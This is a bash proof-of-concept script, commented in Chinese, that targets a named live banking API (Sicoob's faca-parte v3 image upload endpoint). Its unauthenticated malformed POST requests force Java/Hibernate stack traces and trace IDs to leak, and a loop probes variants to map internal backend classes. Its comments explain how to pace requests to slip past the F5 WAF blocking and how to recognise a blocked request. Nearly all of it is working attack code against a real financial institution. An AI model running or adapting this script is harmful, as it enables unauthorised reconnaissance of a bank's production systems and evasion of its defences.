#!/usr/bin/env bash
# faca-parte v3 POST /cadastros/images —— 匿名深栈异常泄露（CWE-209）
# 用法: ./faca_parte_images_javastack.sh [client_id]
# 前置: 无需账号/会话/token；client_id 来自 fap-webview bundle 的 environment 对象
# 注意: ① 本机挂代理必须 --noproxy '*'；② F5 ASM 3-4 次 POST 后全路径封禁、换 IP 无效，建议 ≥60s/请求
set -u
BASE="https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3"
CID="${1:-faca-parte-externo}"
CURL="curl -sk --noproxy '*' -m 30"

echo "== [0] 出口预检：client_id 有效性 + ASM 是否在封 =="
$CURL -o /dev/null -w 'GET /paises -> %{http_code} %{size_download}\n' \
  -H "client_id: $CID" "$BASE/paises"
# 期望 200 / ≈12042B；401/403 → client_id 失效；170B 拒绝报文 → 已被 ASM 封，等 ~60s

echo
echo "== [1] 核心请求：documentoIdentificacao 传数组，进入 Java 落库分支 =="
$CURL -D - -X POST "$BASE/cadastros/images" \
  -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d '{"image":"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==","cadastro":{"documentoIdentificacao":["x"],"cadastroInicial":{"tipoConta":"PF"}},"tipoImagem":"docVerso"}' \
  -o /tmp/fp_images_java.json
echo
echo "---- 关键行 ----"
grep -oE '(bancoob[^"\\]*|javax\.persistence[^"\\]*|org\.hibernate[^"\\]*|"trace_id":"[a-f0-9]+"|"span_id":"[a-f0-9]+")' /tmp/fp_images_java.json | head -10
# 成立判据:
#   HTTP/1.1 400, body ≈514B
#   br.com.bancoob.persistencia.excecao.ViolacaoIntegridadeException
#   javax.persistence.PersistenceException: org.hibernate.exception.ConstraintViolationException
#   trace_id / span_id / trace_flags:"01"
# 若返回 500 / 2384B 的 Express <pre>TypeError cadastroController.js:202 → 未穿透网关（见 kb id=1494）

echo
echo "== [2] 变体：换图片类型与文档字段，试探更深层 DTO/控制器名 =="
for T in docFrente docVerso; do
  echo "--- tipoImagem=$T"
  $CURL -w '\n[%{http_code} %{size_download}B]\n' -X POST "$BASE/cadastros/images" \
    -H "client_id: $CID" -H 'Content-Type: application/json' \
    -d "{\"image\":\"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==\",\"cadastro\":{\"documentoIdentificacao\":[\"1\",\"2\"],\"cadastroInicial\":{\"tipoConta\":\"PF\"}},\"tipoImagem\":\"$T\"}" \
    | tail -6
  sleep 60
done

echo
echo "== 解读 =="
# br.com.bancoob.* = Sicoob/Bancoob 内部 Java 包；javax.persistence/org.hibernate = JPA 落库路径
# trace_id/span_id = 可跨接口做日志关联的追踪 ID
# 影响上限 CWE-209：无读/写/执行面；价值是后端技术栈 + 链路地图
# 失败排查:
#   170B {"mensagens":[...Favor consultar seu Administrador...]} → ASM 封禁，等 60s+
#   000/0B → curl CONNECT 抖动，重发
#   500/2384B Express TypeError → 在网关层被拦，未进入 Java